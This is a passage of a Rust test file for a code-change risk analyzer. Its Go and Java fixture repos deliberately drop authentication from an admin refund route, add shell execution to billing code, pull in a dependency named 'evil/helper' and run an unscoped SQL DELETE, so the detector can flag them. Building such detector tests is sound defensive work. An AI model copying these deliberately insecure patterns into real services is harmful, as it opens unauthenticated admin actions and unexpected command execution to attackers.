        "\n",
        "func RefundOrder(c *gin.Context) {\n",
        "\t_ = exec.Command(\"audit-cli\").Run()\n",
        "\t_, _ = db.Exec(\"INSERT INTO audits VALUES (1)\")\n",
        "}\n",
    );

    let fa = go
        .analyze_file("internal/routes/admin.go", code)
        .expect("analyze go file");
    assert_eq!(fa.module_name, "internal/routes");

    let refund_sym = fa
        .symbols
        .iter()
        .find(|s| s.name == "RefundOrder")
        .expect("RefundOrder symbol");
    assert!(refund_sym.is_public);
    assert!(refund_sym.side_effects.contains(SideEffects::SHELL_EXEC));
    assert!(refund_sym.side_effects.contains(SideEffects::DATABASE));

    assert_eq!(fa.routes.len(), 2);
    assert!(fa.routes.iter().any(|r| {
        r.method == "POST" && r.path == "/api/admin/refund" && r.has_auth_guard
    }));
    assert!(fa.routes.iter().any(|r| {
        r.method == "POST" && r.path == "/api/export" && r.has_auth_guard
    }));
}

#[test]
fn test_end_to_end_go_git_impact() {
    let repo = TempRepo::new("go_e2e");
    repo.init_repo();

    // Commit 1 (BASE)
    repo.write_file(
        "go.mod",
        concat!(
            "module github.com/acme/pay\n",
            "\n",
            "go 1.22\n",
            "\n",
            "require (\n",
            "\tgithub.com/gin-gonic/gin v1.10.0\n",
            ")\n",
        ),
    );
    repo.write_file(
        "internal/billing/billing.go",
        concat!(
            "package billing\n",
            "\n",
            "type Invoice struct {\n",
            "\tUserID int\n",
            "\tAmount float64\n",
            "}\n",
            "\n",
            "func CalculateInvoice(userID int, amount float64) float64 {\n",
            "\treturn amount * 1.1\n",
            "}\n",
        ),
    );
    repo.write_file(
        "internal/routes/admin.go",
        concat!(
            "package routes\n",
            "\n",
            "import \"github.com/acme/pay/internal/billing\"\n",
            "\n",
            "func Register(r *gin.Engine) {\n",
            "\tr.POST(\"/api/admin/refund\", RequireAuth, RefundOrder)\n",
            "}\n",
            "\n",
            "func RefundOrder(c *gin.Context) {\n",
            "\t_ = billing.CalculateInvoice(1, 50.0)\n",
            "}\n",
        ),
    );
    repo.write_file(
        "internal/worker/job.go",
        concat!(
            "package worker\n",
            "\n",
            "import \"github.com/acme/pay/internal/billing\"\n",
            "\n",
            "func RunMonthly(id int) float64 {\n",
            "\treturn billing.CalculateInvoice(id, 99.0)\n",
            "}\n",
        ),
    );
    repo.write_file(
        "internal/utils/format.go",
        "package utils\n\nfunc FormatUSD(v float64) string {\n\treturn \"USD\"\n}\n",
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "base-go"]);

    // Commit 2 (HEAD): risky Go PR
    repo.write_file(
        "go.mod",
        concat!(
            "module github.com/acme/pay\n",
            "\n",
            "go 1.22\n",
            "\n",
            "require (\n",
            "\tgithub.com/gin-gonic/gin v2.0.0\n",
            "\tgithub.com/evil/helper v0.1.0\n",
            ")\n",
        ),
    );
    repo.write_file(
        "internal/billing/billing.go",
        concat!(
            "package billing\n",
            "\n",
            "import \"os/exec\"\n",
            "\n",
            "type Invoice struct {\n",
            "\tUserID   int\n",
            "\tAmount   float64\n",
            "\tCurrency string\n",
            "}\n",
            "\n",
            "func CalculateInvoice(userID int, amount float64, currency string) float64 {\n",
            "\t_ = exec.Command(\"audit-log\", currency).Run()\n",
            "\treturn amount * 1.1\n",
            "}\n",
        ),
    );
    // Drop RequireAuth middleware from POST /api/admin/refund
    repo.write_file(
        "internal/routes/admin.go",
        concat!(
            "package routes\n",
            "\n",
            "import \"github.com/acme/pay/internal/billing\"\n",
            "\n",
            "func Register(r *gin.Engine) {\n",
            "\tr.POST(\"/api/admin/refund\", RefundOrder)\n",
            "}\n",
            "\n",
            "func RefundOrder(c *gin.Context) {\n",
            "\t_ = billing.CalculateInvoice(1, 50.0, \"USD\")\n",
            "}\n",
        ),
    );
    // Cosmetic formatting only
    repo.write_file(
        "internal/utils/format.go",
        concat!(
            "// gofmt\n",
            "package utils\n\n",
            "func FormatUSD(\n",
            "\tv float64,\n",
            ") string {\n",
            "\treturn \"USD\"\n",
            "}\n",
        ),
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "risky-go-pr"]);

    let go_reg = LangRegistry::by_name(Some("go")).expect("go registry");
    let rep = analysis::analyze_diff(repo.path_str(), "HEAD~1", "HEAD", &go_reg)
        .expect("analyze go diff");

    assert_eq!(rep.analyzed_files, 4); // go.mod + billing.go + admin.go + format.go
    assert_eq!(rep.cosmetic_files, 1); // format.go

    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::AuthDrop
            && f.severity == Severity::Critical
            && f.file_path == "internal/routes/admin.go"
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.severity == Severity::Critical
            && f.file_path == "internal/billing/billing.go"
            && f.symbol_name == "CalculateInvoice"
            && f.blast_radius >= 2
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.file_path == "internal/billing/billing.go"
            && f.symbol_name == "Invoice"
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::NewSideEffect
            && f.severity == Severity::High
            && f.file_path == "internal/billing/billing.go"
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::DepsDrift
            && f.severity == Severity::High
            && f.file_path == "go.mod"
            && f.symbol_name == "github.com/gin-gonic/gin"
    }));
}

#[test]
fn test_config_glob_and_toml_parser() {
    assert!(glob_matches("generated/**", "generated/a/b/foo.java"));
    assert!(glob_matches("**/Generated*.java", "src/main/java/GeneratedStub.java"));
    assert!(glob_matches("/api/webhooks/*", "/api/webhooks/stripe"));
    assert!(!glob_matches("/api/webhooks/*", "/api/admin/refund"));

    let cfg = MizuConfig::parse_toml(concat!(
        "lang = \"java\"\n",
        "fail_on = \"high\"\n",
        "ignore = [\n",
        "  \"generated/**\",\n",
        "  \"**/Generated*.java\",\n",
        "]\n",
        "\n",
        "[rules]\n",
        "uncovered_diff = false\n",
        "\n",
        "[auth]\n",
        "public_routes = [\"/api/webhooks/*\"]\n",
    ));
    assert_eq!(cfg.lang.as_deref(), Some("java"));
    assert_eq!(cfg.fail_on, Some(Severity::High));
    assert!(cfg.is_ignored("src/main/java/GeneratedStub.java"));
    assert!(!cfg.rules.uncovered_diff);
    assert!(cfg.rules.auth_drop);
    assert!(cfg.is_allowlisted_public_route("/api/webhooks/stripe"));
}

#[test]
fn test_java_cosmetic_hash_and_spring_boot() {
    let java = java_adapter();

    let v1 = "public class MathUtil { public int add(int a, int b) { return a + b; } }\n";
    let v2_cosmetic = concat!(
        "// Formatted\n",
        "public class MathUtil {\n",
        "    /* sum */\n",
        "    public int add(\n",
        "        int a,\n",
        "        int b\n",
        "    ) {\n",
        "        return a + b;\n",
        "    }\n",
        "}\n",
    );
    let v3_semantic = "public class MathUtil { public int add(int a, int b) { return a - b; } }\n";

    assert_eq!(java.ast_semantic_hash(v1), java.ast_semantic_hash(v2_cosmetic));
    assert_ne!(java.ast_semantic_hash(v1), java.ast_semantic_hash(v3_semantic));

    let spring = concat!(
        "package com.acme.admin;\n",
        "\n",
        "@RestController\n",
        "@RequestMapping(\"/api/admin\")\n",
        "@PreAuthorize(\"hasRole('ADMIN')\")\n",
        "public class AdminController {\n",
        "    @PostMapping(\"/refund\")\n",
        "    public boolean refundOrder(String id) {\n",
        "        new ProcessBuilder(\"audit-cli\").start();\n",
        "        jdbcTemplate.executeUpdate(\"DELETE FROM x\");\n",
        "        return true;\n",
        "    }\n",
        "\n",
        "    @PermitAll\n",
        "    @GetMapping(\"/health\")\n",
        "    public String health() { return \"ok\"; }\n",
        "}\n",
    );

    let fa = java
        .analyze_file("src/main/java/com/acme/admin/AdminController.java", spring)
        .expect("analyze java");
    assert_eq!(fa.module_name, "com.acme.admin.AdminController");
    assert_eq!(fa.routes.len(), 2);
    assert!(fa.routes.iter().any(|r| {
        r.method == "POST" && r.path == "/api/admin/refund" && r.has_auth_guard
    }));
    assert!(fa.routes.iter().any(|r| {
        r.method == "GET" && r.path == "/api/admin/health" && !r.has_auth_guard
    }));

    let refund = fa
        .symbols
        .iter()
        .find(|s| s.name == "AdminController.refundOrder")
        .expect("refundOrder");
    assert!(refund.is_public);
    assert!(refund.side_effects.contains(SideEffects::SHELL_EXEC));
    assert!(refund.side_effects.contains(SideEffects::DATABASE));
}

#[test]
fn test_end_to_end_java_and_mizuchi_toml_config() {
    let repo = TempRepo::new("java_config_e2e");
    repo.init_repo();

    repo.write_file(
        ".mizuchi.toml",
        concat!(
            "ignore = [\"**/Generated*.java\"]\n",
            "\n",
            "[rules]\n",
            "uncovered_diff = false\n",
            "\n",
            "[auth]\n",
            "public_routes = [\"/api/webhooks/*\"]\n",
        ),
    );
    repo.write_file(
        "pom.xml",
        concat!(
            "<project>\n",
            "  <dependencies>\n",
            "    <dependency>\n",
            "      <groupId>org.springframework.boot</groupId>\n",
            "      <artifactId>spring-boot-starter-web</artifactId>\n",
            "      <version>3.2.0</version>\n",
            "    </dependency>\n",
            "  </dependencies>\n",
            "</project>\n",
        ),
    );
    repo.write_file(
        "src/main/java/com/acme/billing/InvoiceService.java",
        concat!(
            "package com.acme.billing;\n",
            "\n",
            "public class InvoiceService {\n",
            "    public double calculateInvoice(long userId, double amount) {\n",
            "        return amount * 1.1;\n",
            "    }\n",
            "}\n",
        ),
    );
    repo.write_file(
        "src/main/java/com/acme/admin/AdminController.java",
        concat!(
            "package com.acme.admin;\n",
            "\n",
            "import com.acme.billing.InvoiceService;\n",
            "\n",
            "@RestController\n",
            "public class AdminController {\n",
            "    @PreAuthorize(\"hasRole('ADMIN')\")\n",
            "    @PostMapping(\"/api/admin/refund\")\n",
            "    public double refund(long userId) {\n",
            "        return new InvoiceService().calculateInvoice(userId, 50.0);\n",
            "    }\n",
            "}\n",
        ),
    );
    repo.write_file(
        "src/main/java/com/acme/worker/BillingJob.java",
        concat!(
            "package com.acme.worker;\n",
            "\n",
            "import com.acme.billing.InvoiceService;\n",
            "\n",
            "public class BillingJob {\n",
            "    public double run(long userId) {\n",
            "        return new InvoiceService().calculateInvoice(userId, 99.0);\n",
            "    }\n",
            "}\n",
        ),
    );
    repo.write_file(
        "src/main/java/com/acme/gen/GeneratedStub.java",
        "package com.acme.gen;\npublic class GeneratedStub { public void oldApi() {} }\n",
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "base-java"]);

    // Commit 2 (HEAD): risky Java changes + ignored GeneratedStub + allowlisted webhook route
    repo.write_file(
        "pom.xml",
        concat!(
            "<project>\n",
            "  <dependencies>\n",
            "    <dependency>\n",
            "      <groupId>org.springframework.boot</groupId>\n",
            "      <artifactId>spring-boot-starter-web</artifactId>\n",
            "      <version>4.0.0</version>\n",
            "    </dependency>\n",
            "  </dependencies>\n",
            "</project>\n",
        ),
    );
    repo.write_file(
        "src/main/java/com/acme/billing/InvoiceService.java",
        concat!(
            "package com.acme.billing;\n",
            "\n",
            "public class InvoiceService {\n",
            "    public double calculateInvoice(long userId, double amount, String currency) {\n",
            "        new ProcessBuilder(\"audit-cli\").start();\n",
            "        return amount * 1.1;\n",
            "    }\n",
            "}\n",
        ),
    );
    repo.write_file(
        "src/main/java/com/acme/admin/AdminController.java",
        concat!(
            "package com.acme.admin;\n",
            "\n",
            "import com.acme.billing.InvoiceService;\n",
            "\n",
            "@RestController\n",
            "public class AdminController {\n",
            "    @PostMapping(\"/api/admin/refund\")\n",
            "    public double refund(long userId) {\n",
            "        return new InvoiceService().calculateInvoice(userId, 50.0, \"USD\");\n",
            "    }\n",
            "\n",
            "    @PostMapping(\"/api/webhooks/stripe\")\n",
            "    public String webhook() { return \"ok\"; }\n",
            "}\n",
        ),
    );
    // Breaking change in ignored file -> must NOT appear in report
    repo.write_file(
        "src/main/java/com/acme/gen/GeneratedStub.java",
        "package com.acme.gen;\npublic class GeneratedStub { public void newApi() {} }\n",
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "risky-java-pr"]);

    let java_reg = LangRegistry::by_name(Some("java")).expect("java registry");
    let rep = analysis::analyze_diff(repo.path_str(), "HEAD~1", "HEAD", &java_reg)
        .expect("analyze java diff");

    // GeneratedStub.java ignored by .mizuchi.toml -> only 3 analyzed (pom.xml, InvoiceService, AdminController)
    assert_eq!(rep.analyzed_files, 3);
    assert!(!rep
        .file_impacts
        .iter()
        .any(|f| f.path.contains("GeneratedStub.java")));

    // uncovered_diff disabled by .mizuchi.toml
    assert!(!rep
        .findings
        .iter()
        .any(|f| f.code == FindingCode::UncoveredDiff));

    // /api/webhooks/stripe allowlisted by .mizuchi.toml -> no PUBLIC-ROUTE
    assert!(!rep
        .findings
        .iter()
        .any(|f| f.code == FindingCode::PublicRoute));

    // AUTH-DROP, CONTRACT-BREAK (blast >= 2), NEW-SIDE-EFFECT, and DEPS-DRIFT must all fire!
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::AuthDrop
            && f.severity == Severity::Critical
            && f.file_path.ends_with("AdminController.java")
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.severity == Severity::Critical
            && f.symbol_name == "InvoiceService.calculateInvoice"
            && f.blast_radius >= 2
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::NewSideEffect
            && f.severity == Severity::High
            && f.file_path.ends_with("InvoiceService.java")
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::DepsDrift
            && f.severity == Severity::High
            && f.file_path == "pom.xml"
    }));
}
